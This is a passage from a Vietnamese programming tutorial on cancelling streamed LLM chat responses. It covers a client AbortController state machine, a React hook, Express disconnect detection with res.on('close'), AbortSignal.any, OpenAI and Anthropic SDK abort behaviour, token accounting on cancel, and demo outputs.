<li><strong>Giữ nguyên chữ đã nhận, tuyệt đối KHÔNG hiện bảng lỗi đỏ:</strong> Khi huỷ một <code>GET</code> JSON, bạn vứt bỏ kết quả. Nhưng khi huỷ một câu trả lời AI ở từ thứ 40, người dùng muốn <strong>giữ nguyên 40 từ đó trên màn hình</strong> kèm nhãn nhẹ nhàng kiểu <code>stopped</code> ("Đã dừng tạo") — tuyệt đối không ghi đè bằng hộp báo lỗi đỏ "Mất mạng!", và <strong>càng không được</strong> tự động gọi thử lại (auto-retry)!</li>
<li><strong>Chống đè chữ khi gửi câu mới bằng bộ đếm <code>turnId</code> (mã lượt tăng dần):</strong> Khi người dùng gõ câu số 2 lúc câu số 1 chưa xong, bạn vừa gọi <code>stop()</code> cho câu 1 vừa tăng <code>turnId</code>. Mọi bước cập nhật giao diện đều kiểm tra <code>if (turnId !== activeTurnId) return</code> để mẩu chữ rơi rớt cuối cùng của câu 1 không bao giờ chui nhầm vào bong bóng của câu 2.</li>
</ol>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">idle (nhàn rỗi)</div><div class="lz-nsub">Không có controller đang chạy; nút Gửi mở, nút Dừng ẩn.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">connecting (đang chờ prefill / TTFT)</div><div class="lz-nsub"><code>fetch(POST, { signal })</code> đang bay; bật nút Dừng NGAY lập tức để người dùng huỷ được cả khi chờ token đầu quá lâu.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">streaming (đang chảy chữ)</div><div class="lz-nsub"><code>reader.read()</code> nối từng mẩu delta qua <code>TextDecoder({ stream: true })</code>; nút Dừng đang hiện.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">stopped (người dùng chủ động dừng)</div><div class="lz-nsub"><code>controller.signal.aborted === true</code>; giữ nguyên chữ đã nhận, <code>uiError = null</code>, gọi <code>reader.cancel()</code>, đổi nút Dừng về nút Gửi.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">completed / error (xong hoặc lỗi thật)</div><div class="lz-nsub">Nhận đủ <code>event: done</code>, HOẶC gặp lỗi mạng/máy chủ thật (lúc này mới hiện thông báo lỗi kèm nút thử lại).</div></div></div>
</div>

<h4>Chạy thử từng bước 2: Kiểm thử đủ 3 kịch bản huỷ phía client bằng Web Streams thật</h4>
<p>Node 22+ / 26+ tích hợp sẵn đúng bộ API <code>fetch</code>, <code>AbortController</code>, <code>ReadableStream</code> (luồng đọc dữ liệu) và <code>TextDecoder</code> như trình duyệt hiện đại. Trong <code>chay/llm-3-4-huy-stream/02-client-abort-cac-pha-va-giu-text.mjs</code>, ta cho máy trạng thái <code>createChatClient</code> chạy qua 3 kịch bản thật: (A) huỷ ngay trong pha chờ prefill trước khi nhận header 200, (B) huỷ giữa stream sau 6 delta mà vẫn giữ nguyên vẹn chữ tiếng Việt UTF-8, và (C) gửi đè Lượt 2 (phòng B201) khi Lượt 1 (phòng A101) đang chảy dở:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-4-huy-stream/02-client-abort-cac-pha-va-giu-text.mjs (trích: máy trạng thái client)</span>
  function stop(reason = 'USER_STOP') {
    if (activeController &amp;&amp; !activeController.signal.aborted) {
      activeController.abort(new Error(reason));
    }
  }

  async function send(message, { onDelta } = {}) {
    <span class="tok-comment">// Gửi câu mới ⇒ huỷ ngay lượt cũ nếu đang chạy</span>
    stop('SUPERSEDED_BY_NEW_TURN');

    const turnId = ++activeTurnId;
    const controller = new AbortController();
    activeController = controller;
    state.status = 'connecting';
    state.text = '';
    state.uiError = null;
    state.deltas = 0;
    state.abortedPhase = null;

    let reader = null;
    let sawDone = false;
    let sawServerError = false;
    try {
      const resp = await fetch(&#96;&#36;{baseUrl}/api/chat/stream&#96;, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ message }),
        signal: controller.signal,
      });
      if (!resp.ok) throw new Error(&#96;HTTP_&#36;{resp.status}&#96;);
      if (turnId !== activeTurnId) return { ...state };

      state.status = 'streaming';
      reader = resp.body.getReader();
      const decoder = new TextDecoder('utf-8');
      let buf = '';

      while (true) {
        const { value, done } = await reader.read();
        if (done) break;
        if (turnId !== activeTurnId || controller.signal.aborted) break;

        buf += decoder.decode(value, { stream: true });
        const frames = buf.split('&#92;n&#92;n');
        buf = frames.pop() ?? '';

        for (const frame of frames) {
          const eventLine = frame.split('&#92;n').find((l) =&gt; l.startsWith('event:'));
          const dataLine = frame.split('&#92;n').find((l) =&gt; l.startsWith('data:'));
          if (!dataLine) continue;
          const ev = eventLine ? eventLine.slice(6).trim() : 'message';
          const payload = JSON.parse(dataLine.slice(5).trim());

          if (ev === 'delta' &amp;&amp; payload.text) {
            state.text += payload.text;
            state.deltas++;
            onDelta?.(state.deltas, payload.text);
          } else if (ev === 'done') {
            sawDone = true;
            state.status = 'completed';
          } else if (ev === 'error') {
            sawServerError = true;
            state.status = 'error';
            state.uiError = payload.code ?? payload.message ?? 'STREAM_ERROR';
            break;
          }
        }
        if (sawServerError || sawDone || controller.signal.aborted) break;
      }

      if (turnId === activeTurnId &amp;&amp; !sawDone &amp;&amp; !sawServerError) {
        if (controller.signal.aborted) {
          state.status = 'stopped';
          state.abortedPhase = 'mid_stream';
        } else {
          <span class="tok-comment">// Luồng đóng sớm (đứt mạng hoặc server đóng không gửi event: done) ⇒ KHÔNG báo nhầm completed</span>
          state.status = 'error';
          state.uiError = 'STREAM_TRUNCATED';
        }
      }
    } catch (err) {
      <span class="tok-comment">// Luôn kiểm tra controller.signal.aborted (đúng ở cả trình duyệt lẫn Node/Vitest)</span>
      if (controller.signal.aborted) {
        if (turnId === activeTurnId) {
          state.abortedPhase = state.deltas === 0 ? 'prefill_before_headers' : 'mid_stream';
          state.status = 'stopped';
          state.uiError = null; <span class="tok-comment">// KHÔNG bật banner lỗi đỏ khi chính người dùng bấm Dừng</span>
        }
      } else if (turnId === activeTurnId) {
        state.status = 'error';
        state.uiError = err.message;
      }
    } finally {
      if (reader) {
        await reader.cancel().catch(() =&gt; {});
        reader.releaseLock();
      }
      if (activeController === controller) activeController = null;
    }
    return { ...state };
  }</code></pre>

<pre><code class="language-bash">node chay/llm-3-4-huy-stream/02-client-abort-cac-pha-va-giu-text.mjs</code></pre>
<div class="out">=== Demo 2: Client AbortController qua 3 kịch bản thật ===
[A. Huỷ lúc prefill]  status=stopped | phase=prefill_before_headers | uiError=null | deltas=0 | keptChars=0
[B. Huỷ giữa stream]  status=stopped | phase=mid_stream | uiError=null | deltas=6 | keptText="Phòng A101 tầng một có hai"
[C. Gửi đè Turn 2]    status=completed | turn1Ended=true | leakedA101=false | finalText="Phòng B201 tầng hai trống ca chiều thứ Năm từ mười ba giờ tới mười bảy giờ, có sẵn mười bộ cảm biến IoT."
LLM nhatKy (4 gọi tới LLM): [{"trangThai":200,"huy":true},{"trangThai":200,"huy":true},{"trangThai":200,"huy":true},{"trangThai":200,"huy":false}]</div>

<p>Để ý hai chi tiết rất hay trong output chạy thật này: thứ nhất, ở <strong>Kịch bản A</strong>, người dùng huỷ ở mốc 70 ms trong lúc máy chủ LLM còn đang ở pha chờ prefill/TTFT 180 ms (<code>treDauMs: 180</code>) và chưa trả header HTTP 200. Lệnh <code>await fetch(...)</code> phía client ném lỗi huỷ êm với <code>phase=prefill_before_headers</code>, <code>uiError=null</code>, còn Express lập tức truyền tín hiệu huỷ lên trên nên LLM ghi <code>huy: true</code> ở lượt gọi #1 (vì thế <code>LLM nhatKy</code> có đủ 4 lượt gọi: Kịch bản A bị huỷ trong pha prefill <code>huy: true</code>, Kịch bản B bị huỷ giữa stream <code>huy: true</code>, Kịch bản C Lượt 1 bị huỷ <code>huy: true</code>, và Kịch bản C Lượt 2 xong trọn vẹn <code>huy: false</code>). Huỷ trong pha prefill tránh được việc sinh output token, nhưng như Mục 3–4 giải thích, phần input token đã prefill thường vẫn bị tính tiền (tuỳ chính sách billing của nhà cung cấp). Thứ hai, ở <strong>Kịch bản C</strong>, <code>leakedA101=false</code> — không một chữ thừa nào của phòng A101 lọt sang câu trả lời phòng B201.</p>

<p>Dưới đây là cách lắp máy trạng thái đó vào một React custom hook (chúng ta sẽ ráp giao diện chat hoàn chỉnh ở <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">Bài 8.2</a>). <strong>Đoạn nào MỚI so với Demo 2:</strong> vòng lặp đọc/parse khung SSE y hệt Demo 2 (chỉ đổi ghi <code>state.*</code> thành gọi <code>setState</code> của React), nên ở đây ta rút gọn lại đúng <strong>ba điểm mới của React</strong>: giữ controller và <code>turnId</code> trong <code>useRef</code>, tự huỷ khi unmount bằng <code>useEffect</code>, và nối callback vào <code>setState</code>. <em>(Đoạn React minh hoạ, không chạy trong môi trường không có trình duyệt/React.)</em></p>

<pre><code class="language-typescript"><span class="tok-comment">// Minh hoạ React hook (không chạy trong sandbox) — phần đọc/parse khung SSE dùng lại y hệt Demo 2,</span>
<span class="tok-comment">// chỉ giữ lại 3 điểm MỚI của React: useRef, cleanup khi unmount và cập nhật setState.</span>
import { useCallback, useEffect, useRef, useState } from 'react';

export function useLabFlowStream() {
  const controllerRef = useRef&lt;AbortController | null&gt;(null);
  const turnIdRef = useRef(0);
  const [status, setStatus] = useState&lt;'idle' | 'connecting' | 'streaming' | 'stopped' | 'completed' | 'error'&gt;('idle');
  const [text, setText] = useState('');
  const [error, setError] = useState&lt;string | null&gt;(null);

  const stop = useCallback(() =&gt; {
    controllerRef.current?.abort(new Error('USER_STOP'));
  }, []);

  <span class="tok-comment">// Điểm mới React #1: tự huỷ stream nếu người dùng chuyển trang hoặc component bị tháo (unmount)</span>
  useEffect(() =&gt; () =&gt; controllerRef.current?.abort(new Error('UNMOUNT')), []);

  const send = useCallback(async (message: string) =&gt; {
    <span class="tok-comment">// Điểm mới React #2: giữ controller &amp; turnId trong useRef (đổi giá trị mà không gây re-render)</span>
    controllerRef.current?.abort(new Error('SUPERSEDED'));
    const turnId = ++turnIdRef.current;
    const ac = new AbortController();
    controllerRef.current = ac;

    setStatus('connecting');
    setText('');
    setError(null);

    try {
      const resp = await fetch('/api/chat/stream', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ message }),
        signal: ac.signal,
      });
      if (!resp.ok || !resp.body) throw new Error(&#96;HTTP &#36;{resp.status}&#96;);
      if (turnId !== turnIdRef.current) return;

      setStatus('streaming');
      <span class="tok-comment">// Điểm mới React #3: dùng lại đúng vòng lặp SSE của Demo 2 (TextDecoder + split('&#92;n&#92;n') + reader.cancel/releaseLock),</span>
      <span class="tok-comment">// chỉ chuyển state.* thành setState và giữ nguyên chốt chặn turnId !== turnIdRef.current:</span>
      const outcome = await consumeSseLikeDemo2(resp.body, ac.signal, {
        isStale: () =&gt; turnId !== turnIdRef.current,
        onDelta: (chunkText) =&gt; setText((prev) =&gt; prev + chunkText),
        onServerError: (msg) =&gt; { setStatus('error'); setError(msg); },
      });

      if (turnId === turnIdRef.current) {
        if (outcome === 'done') setStatus('completed');
        else if (ac.signal.aborted) setStatus('stopped');
        else if (outcome === 'truncated') { setStatus('error'); setError('Stream đóng bất ngờ trước khi trả lời xong'); }
      }
    } catch (err) {
      if (turnId !== turnIdRef.current) return;
      if (ac.signal.aborted) setStatus('stopped');
      else { setStatus('error'); setError(err instanceof Error ? err.message : 'Lỗi kết nối stream'); }
    } finally {
      if (controllerRef.current === ac) controllerRef.current = null;
    }
  }, []);

  return { status, text, error, send, stop };
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — coi <code>AbortError</code> do người dùng bấm Dừng như lỗi mất mạng (hoặc tự động gọi lại!).</strong> Nếu khối <code>catch</code> quên dòng <code>if (ac.signal.aborted)</code>, bấm Dừng sẽ làm bật lên thông báo đỏ "Mất kết nối máy chủ" — và tệ hơn, nếu bạn bọc <code>fetch</code> trong hàm tự động thử lại (auto-retry), bấm Dừng lại kích hoạt ngay Lần thử lại #1, làm "hồi sinh" đúng câu trả lời AI mà người dùng vừa muốn tắt!</p></div>

<h3>3. Phía backend: bắt tín hiệu ngắt kết nối đúng cách trong Express (bẫy <code>req.on('close')</code>) và nối tín hiệu xuống OpenAI / Anthropic</h3>

<h4>3.1. Bắt tín hiệu client ngắt kết nối đúng cách: vì sao <code>req.on('close')</code> là cái bẫy</h4>
<p>Hãy tưởng tượng hệ thống chuông ở nhà hàng. Một công tắc kêu leng keng khi nhân viên phục vụ <em>đưa xong tờ giấy gọi món</em> vào bếp; một cảm biến hoàn toàn khác mới báo khi <em>khách đứng dậy rời khỏi bàn</em>. Gắn hàm huỷ stream vào <code>req.on('close')</code> trên route <code>POST</code> giống hệt việc nối còi báo khách bỏ bàn vào chiếc chuông giao giấy gọi món!</p>
<p>Đây là lỗi kinh điển nhất trong các bài hướng dẫn Express SSE mà rất nhiều lập trình viên mới đi làm bị dính: trong Node.js hiện đại (từ bản 16 trở lên, gồm Node 22 LTS và Node 26), đối tượng <code>req</code> (<code>IncomingMessage</code>) là một <strong>luồng đọc phần thân request (request body stream)</strong>. Khi bạn bật middleware <code>app.use(express.json())</code> cho route <code>POST /api/chat/stream</code>, Express đọc cạn toàn bộ JSON body <em>trước</em> khi hàm xử lý của bạn chạy. Ngay khi luồng đọc body kết thúc, <code>req</code> phát ra sự kiện <code>'close'</code> ngay cả khi kết nối TCP của khách vẫn đang mở toang để chờ SSE! Vì vậy nếu bạn viết <code>req.on('close', () =&gt; upstreamAbort.abort())</code>, bạn sẽ tự tay chặt cụt cả những request hoàn toàn khoẻ mạnh.</p>
<p>Cách làm ĐÚNG là lắng nghe <strong><code>res.on('close', ...)</code></strong> kết hợp kiểm tra <strong><code>!res.writableEnded</code></strong> (khác biệt ngắn gọn: <code>res.writableEnded</code> chuyển sang <code>true</code> ngay lúc code bạn gọi <code>res.end()</code>, còn <code>res.writableFinished</code> chỉ thành <code>true</code> sau khi toàn bộ dữ liệu đệm đã xả xong xuống socket hệ điều hành):</p>
<ul>
<li>Nếu stream chạy xong bình thường, code của bạn gọi <code>res.end()</code> trước → <code>res.writableEnded</code> đổi thành <code>true</code> → sau đó <code>res</code> mới phát sự kiện <code>'close'</code> (đóng bình thường, <code>premature = false</code>).</li>
<li>Nếu người dùng bấm Dừng hoặc đóng tab giữa chừng, socket TCP đứt <em>trước</em> khi bạn kịp gọi <code>res.end()</code> → <code>res</code> phát sự kiện <code>'close'</code> trong lúc <code>res.writableEnded === false</code> (đóng sớm bất thường, <code>premature = true</code>) → lập tức gọi <code>clientAbort.abort()</code>!</li>
</ul>

<h4>3.2. Gộp ba nguồn huỷ độc lập bằng <code>AbortSignal.any()</code></h4>
<p>Ngoài production, một lời gọi LLM phía backend cần dừng được vì <strong>ba lý do độc lập</strong>, không chỉ riêng việc client ngắt:</p>
<ol>
<li><strong>Client ngắt kết nối:</strong> <code>clientAbort.signal</code> kích từ <code>res.on('close')</code>.</li>
<li><strong>Hết giờ cứng (hard wall-clock timeout):</strong> <code>AbortSignal.timeout(90_000)</code> là trần tổng thời lượng chặn nhà cung cấp treo giam slot VPS mãi mãi. Đây là cơ chế <em>khác</em> với lỗi HTTP 524 của Cloudflare (như trên cuongthai.com): 524 xảy ra khi <em>không có byte nào</em> về trong khoảng ~100–125 giây (kể cả lúc chờ prefill im lặng), nên với stream dài ta giữ kết nối sống bằng heartbeat <code>: ping</code>; còn hard timeout 90 giây là trần tổng thời lượng để chặn luồng chạy quá lâu hoặc bị treo (đọc thêm <a href="/courses/nginx/learn?lessonSlug=nginx-3-4-timeout">Nginx — Bài 3.4 (Timeout)</a>).</li>
<li><strong>Tắt máy chủ êm đẹp khi deploy (graceful shutdown):</strong> <code>shutdownAbort.signal</code> kích khi nhận tín hiệu hệ điều hành <code>SIGTERM</code> lúc Docker tráo container Express mới trên VPS.</li>
</ol>
<p>Node 20+ / 22+ tích hợp sẵn hàm <strong><code>AbortSignal.any([clientAbort.signal, timeoutSignal, shutdownSignal])</code></strong> (gộp nhiều tín hiệu huỷ thành một) — không cần cài thêm thư viện nào. Chỉ một biến <code>signal</code> duy nhất truyền thẳng vào SDK OpenAI hoặc Anthropic là xong!</p>

<h4>3.3. Khác biệt sống còn giữa SDK OpenAI và Anthropic khi huỷ giữa stream</h4>
<p>Ngay sau khi nối <code>AbortSignal.any()</code> vào SDK, hãy chú ý một <strong>khác biệt cực kỳ tinh vi giữa hai SDK chính thức</strong> (đã kiểm chứng trực tiếp trong mã nguồn <code>node_modules/openai/core/streaming.mjs</code> bản 5.23.2 và <code>node_modules/@anthropic-ai/sdk/lib/MessageStream.mjs</code> bản 1.15.0):</p>
<table>
<thead>
<tr>
<th>SDK &amp; Hàm gọi</th>
<th>Cách truyền <code>signal</code></th>
<th>Chuyện gì xảy ra khi bị huỷ giữa stream?</th>
<th>Backend BẮT BUỘC nhận diện huỷ bằng cách nào</th>
</tr>
</thead>
<tbody>
<tr>
<td><code>openai</code> v5.23.2<br><code>chat.completions.create({ stream: true }, { signal })</code></td>
<td>Tham số thứ 2: <code>{ signal }</code> (hoặc gọi <code>stream.controller.abort()</code>)</td>
<td><strong>Thoát êm không ném lỗi (silent exit)!</strong> Vòng <code>for await</code> kết thúc im ắng vì <code>Stream.fromSSEResponse</code> bắt <code>isAbortError</code> rồi <code>return</code> (chỉ ném <code>APIUserAbortError</code> nếu huỷ <em>trước khi</em> nhận header HTTP — ngay ở <code>await chat.completions.create(...)</code>).</td>
<td>BẮT BUỘC kiểm tra <code>if (combinedSignal.aborted)</code> ngay sau vòng lặp — cấm nghĩ "không có exception = đã trả lời xong"!</td>
</tr>
<tr>
<td><code>@anthropic-ai/sdk</code> v1.15.0<br><code>messages.create({ stream: true }, { signal })</code></td>
<td>Tham số thứ 2: <code>{ signal }</code></td>
<td><strong>Thoát êm không ném lỗi!</strong> Cùng cơ chế lớp <code>Stream</code> bậc thấp (chỉ ném lỗi nếu huỷ trước khi có header).</td>
<td>Kiểm tra <code>if (combinedSignal.aborted)</code> ngay sau vòng lặp.</td>
</tr>
<tr>
<td><code>@anthropic-ai/sdk</code> v1.15.0<br><code>messages.stream(params, { signal })</code></td>
<td>Tham số thứ 2: <code>{ signal }</code> (hoặc gọi <code>stream.abort()</code>)</td>
<td><strong>Ném lỗi <code>APIUserAbortError</code></strong> ngay trong vòng <code>for await (const event of stream)</code> (lúc đang chờ sự kiện kế tiếp) cũng như khi <code>await stream.finalMessage()</code> / <code>stream.done()</code> (và phát sự kiện <code>'abort'</code>).</td>
<td>Bắt lỗi trong <code>catch</code> + kiểm tra <code>combinedSignal.aborted</code> (hoặc <code>err instanceof Anthropic.APIUserAbortError</code>).</td>
</tr>
</tbody>
</table>

<h4>3.4. Cách tính phí và dữ liệu <code>usage</code> khi huỷ stream giữa chừng</h4>
<p>Hiểu đúng cách nhà cung cấp hạch toán và trả số liệu <code>usage</code> khi bạn cắt luồng giữa chừng (chính sách tính phí cụ thể tuỳ từng nhà cung cấp, hãy đọc kỹ trang giá và tài liệu billing chính thức của họ):</p>
<ul>
<li><strong>Phần input đã prefill thường vẫn bị tính phí:</strong> Pha đọc đề (prefill) xử lý toàn bộ system prompt, lịch sử hội thoại và câu hỏi người dùng trước khi token đầu ra #1 xuất hiện; chính sách cụ thể khi huỷ sớm tuỳ từng nhà cung cấp.</li>
<li><strong>Phần output đã sinh tới thời điểm ngắt thường vẫn bị tính phí:</strong> Việc huỷ giúp bạn tiết kiệm <em>phần chưa sinh</em> phía sau (như trong Demo 1: dừng ở 5/105 chunk), chứ không phải trả 0 đồng — và thực tế có thể phát sinh thêm vài token đang nằm trên đường ống GPU hoặc bộ đệm gửi TCP trước khi nhà cung cấp nhận ra kết nối đã đóng.</li>
<li><strong>Con số <code>output_tokens</code> cuối cùng bị mất khi huỷ giữa chừng (khác nhau giữa hai nhà cung cấp):</strong> Phía <strong>Anthropic</strong> gửi sẵn <code>input_tokens</code> ngay từ sự kiện <code>message_start</code> đầu luồng, còn tổng <code>output_tokens</code> cuối nằm ở <code>message_delta</code> — nên khi huỷ giữa chừng bạn vẫn biết số input nhưng mất con số output chốt cuối. Phía <strong>OpenAI</strong> chỉ gửi <code>usage</code> ở chunk cuối trước <code>[DONE]</code> (nếu có bật <code>stream_options: { include_usage: true }</code>), nên cắt sớm là mất cả hai con số từ nhà cung cấp. Vì vậy trong khối <code>finally</code>, nếu thiếu số thật (đặc biệt là output), backend phải dự phòng bằng ước lượng từ phần chữ đã đẩy ra (<code>usageSource: 'estimated_on_cancel'</code>) để sổ chi phí và hạn mức không bị ghi thành <code>0</code>!</li>
</ul>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Trình duyệt (React)</span><span class="lz-v"><code>controllerRef.current.abort()</code> hoặc đóng tab chặt kết nối HTTP phía client và giữ nguyên chữ đã nhận.</span></div>
<div class="lz-layer"><span class="lz-k">Cloudflare / nginx</span><span class="lz-v">Phải giữ <code>proxy_ignore_client_abort off;</code> để nginx truyền tín hiệu ngắt xuống Express thay vì che mất.</span></div>
<div class="lz-layer"><span class="lz-k">Express 5 handler</span><span class="lz-v">Lắng nghe <code>res.on('close')</code> kèm kiểm tra <code>!res.writableEnded</code> (TUYỆT ĐỐI không dùng <code>req.on('close')</code> sau <code>express.json()</code>).</span></div>
<div class="lz-layer"><span class="lz-k">AbortSignal.any</span><span class="lz-v">Gộp <code>clientAbort.signal</code> + <code>AbortSignal.timeout(ms)</code> + <code>shutdownAbort.signal</code> thành một tín hiệu duy nhất.</span></div>
<div class="lz-layer"><span class="lz-k">OpenAI / Anthropic</span><span class="lz-v">SDK đóng socket HTTP đi lên nhà cung cấp; backend kiểm tra <code>combinedSignal.aborted</code> trong <code>finally</code> và ghi sổ ước lượng token khi huỷ.</span></div>
</div>

<h4>Chạy thử từng bước 3: Tự mắt kiểm chứng bẫy <code>req.on('close')</code> và thử <code>AbortSignal.any</code> trên cả hai SDK</h4>
<p>Chạy <code>chay/llm-3-4-huy-stream/03-bay-req-close-va-huy-hai-sdk.mjs</code>. Phần A gửi một request <code>POST</code> hoàn toàn bình thường (client <strong>KHÔNG</strong> hề huỷ!) rồi in thời điểm nổ của <code>req.on('close')</code> so với <code>res.on('close')</code>. Phần B chạy 3 bài kiểm thật trên endpoint hợp nhất: OpenAI bị client huỷ, Anthropic <code>messages.stream()</code> bị client huỷ, và OpenAI chạm hard timeout 130 ms:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-4-huy-stream/03-bay-req-close-va-huy-hai-sdk.mjs (trích: route Phần A + Phần B)</span>
<span class="tok-comment">// ── PHẦN A: Soi chính xác thời điểm req.on('close') vs res.on('close') sau express.json() ──</span>
app.post('/api/probe-close', async (req, res) =&gt; {
  probeEvents.push(&#96;handler_enter: req.complete=&#36;{req.complete} req.readableEnded=&#36;{req.readableEnded} res.writableEnded=&#36;{res.writableEnded}&#96;);

  req.on('close', () =&gt; {
    probeEvents.push(&#96;req_close: req.complete=&#36;{req.complete} res.writableEnded=&#36;{res.writableEnded}&#96;);
  });
  res.on('close', () =&gt; {
    probeEvents.push(&#96;res_close: res.writableEnded=&#36;{res.writableEnded} premature=&#36;{!res.writableEnded}&#96;);
  });

  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.flushHeaders();

  sendSse(res, 'delta', { text: 'Đang kiểm tra vòng đời req/res...' });
  await new Promise((r) =&gt; setTimeout(r, 80));
  sendSse(res, 'done', { ok: true });
  res.end();
});

<span class="tok-comment">// ── PHẦN B: Endpoint chuẩn hỗ trợ cả OpenAI &amp; Anthropic với AbortSignal.any ──</span>
app.post('/api/chat/unified', async (req, res) =&gt; {
  const { provider = 'openai', message, hardTimeoutMs = 5000 } = req.body;
  const clientAbort = new AbortController();
  res.on('close', () =&gt; {
    if (!res.writableEnded) {
      clientAbort.abort(new Error('CLIENT_DISCONNECTED'));
    }
  });

  const timeoutSignal = AbortSignal.timeout(hardTimeoutMs);
  const combinedSignal = AbortSignal.any([
    clientAbort.signal,
    timeoutSignal,
    shutdownAbort.signal,
  ]);
  <span class="tok-comment">// Đặt header SSE + res.flushHeaders()</span>
  let deltasSent = 0, partialText = '', threwInLoop = false, caughtName = null, providerUsage = null, errorSent = false;
  try {
    if (provider === 'openai') {
      const stream = await openai.chat.completions.create(
        { model: 'MODEL_OA', stream: true, stream_options: { include_usage: true }, messages: [{ role: 'user', content: message }] },
        { signal: combinedSignal },
      );
      for await (const chunk of stream) {
        if (combinedSignal.aborted) break;
        const text = chunk.choices?.[0]?.delta?.content;
        if (text) { deltasSent++; partialText += text; sendSse(res, 'delta', { text }); }
        if (chunk.usage) providerUsage = chunk.usage;
      }
    } else {
      const stream = anthropic.messages.stream(
        { model: 'MODEL_AN', max_tokens: 300, messages: [{ role: 'user', content: message }] },
        { signal: combinedSignal },
      );
      for await (const event of stream) {
        if (combinedSignal.aborted) break;
        if (event.type === 'content_block_delta' &amp;&amp; event.delta.type === 'text_delta') {
          deltasSent++; partialText += event.delta.text; sendSse(res, 'delta', { text: event.delta.text });
        }
      }
      const finalMsg = await stream.finalMessage();
      providerUsage = finalMsg.usage;
    }
    if (!combinedSignal.aborted) sendSse(res, 'done', { finishReason: 'stop', usage: providerUsage });
  } catch (err) {
    threwInLoop = true;
    caughtName = err?.constructor?.name ?? 'Error';
    if (timeoutSignal.aborted &amp;&amp; !clientAbort.signal.aborted) {
      sendSse(res, 'error', { code: 'STREAM_TIMEOUT', message: 'Quá thời gian tối đa của lượt trả lời' });
      errorSent = true;
    } else if (shutdownAbort.signal.aborted &amp;&amp; !clientAbort.signal.aborted) {
      sendSse(res, 'error', { code: 'SERVER_SHUTDOWN', message: 'Máy chủ đang tắt để cập nhật' });
      errorSent = true;
    } else if (!combinedSignal.aborted) {
      sendSse(res, 'error', { code: 'UPSTREAM_ERROR', message: err.message });
      errorSent = true;
    }
  } finally {
    <span class="tok-comment">// Kể cả khi OpenAI thoát êm không ném lỗi, vẫn phân loại chuẩn xác qua các signal!</span>
    let status = !combinedSignal.aborted &amp;&amp; !threwInLoop ? 'completed' : 'error';
    let cancelReason = null;
    if (clientAbort.signal.aborted) {
      status = 'cancelled';
      cancelReason = 'CLIENT_DISCONNECTED';
    } else if (timeoutSignal.aborted) {
      status = 'timeout';
      cancelReason = 'HARD_TIMEOUT';
      if (!errorSent &amp;&amp; !clientAbort.signal.aborted &amp;&amp; !res.writableEnded) {
        sendSse(res, 'error', { code: 'STREAM_TIMEOUT', message: 'Quá thời gian tối đa của lượt trả lời' });
      }
    } else if (shutdownAbort.signal.aborted) {
      status = 'shutdown';
      cancelReason = 'SERVER_SHUTDOWN';
      if (!errorSent &amp;&amp; !clientAbort.signal.aborted &amp;&amp; !res.writableEnded) {
        sendSse(res, 'error', { code: 'SERVER_SHUTDOWN', message: 'Máy chủ đang tắt để cập nhật' });
      }
    }

    const usageSource = providerUsage ? 'provider' : 'estimated_on_cancel';
    const loggedInputTokens = providerUsage?.prompt_tokens ?? providerUsage?.input_tokens ?? estimateTokens(message);
    const loggedOutputTokens =
      providerUsage?.completion_tokens ?? providerUsage?.output_tokens ?? (partialText.length ? estimateTokens(partialText) : 0);
    auditLog.push({ provider, status, cancelReason, threwInLoop, caughtName, deltasSent, usageSource, loggedInputTokens, loggedOutputTokens });
    if (!res.writableEnded) res.end();
  }
});</code></pre>

<pre><code class="language-bash">node chay/llm-3-4-huy-stream/03-bay-req-close-va-huy-hai-sdk.mjs</code></pre>
<div class="out">=== Phần A: Vòng đời req.on("close") vs res.on("close") trên POST + express.json() ===
  handler_enter: req.complete=true req.readableEnded=true res.writableEnded=false
  req_close: req.complete=true res.writableEnded=false
  res_close: res.writableEnded=true premature=false
=== Phần B: AbortSignal.any trên OpenAI SDK vs Anthropic SDK ===
[B1. OpenAI (client huỷ)] status=cancelled reason=CLIENT_DISCONNECTED | threwInLoop=false (silent_exit) | deltas=5 | usage=estimated_on_cancel(in=9,out=6) | clientErr=none | llm.huy=true
[B2. Anthropic (client huỷ)] status=cancelled reason=CLIENT_DISCONNECTED | threwInLoop=true (APIUserAbortError) | deltas=5 | usage=estimated_on_cancel(in=9,out=6) | clientErr=none | llm.huy=true
[B3. OpenAI (hard timeout 130ms)] status=timeout reason=HARD_TIMEOUT | threwInLoop=false (silent_exit) | deltas=5 | usage=estimated_on_cancel(in=9,out=6) | clientErr=STREAM_TIMEOUT | llm.huy=true</div>

<p>Nhìn Phần A mà xem — đó là lý do tự tay chạy đo luôn ăn đứt đoán mò. Trên một <strong>request POST khoẻ mạnh không hề ngắt kết nối</strong>, sự kiện <code>req_close</code> đã nổ ngay khi <code>res.writableEnded=false</code>! Ai gắn <code>upstreamAbort.abort()</code> vào <code>req.on('close')</code> sẽ tự tay giết chết mọi luồng chat POST hợp lệ. Ngược lại, <code>res_close</code> chỉ nổ sau khi ta gọi <code>res.end()</code> với <code>res.writableEnded=true</code> (<code>premature=false</code>). Còn ở Phần B: OpenAI thoát êm (<code>threwInLoop=false</code>) ở cả B1 lẫn B3, còn Anthropic <code>messages.stream()</code> ném <code>APIUserAbortError</code> (<code>threwInLoop=true</code>) ở B2 — nhưng nhờ kiểm tra <code>clientAbort.signal.aborted</code> và <code>timeoutSignal.aborted</code> trong <code>finally</code>, cả ba tình huống đều ghi nhận đúng trạng thái và B3 vẫn gửi được <code>clientErr=STREAM_TIMEOUT</code> về cho client.</p>

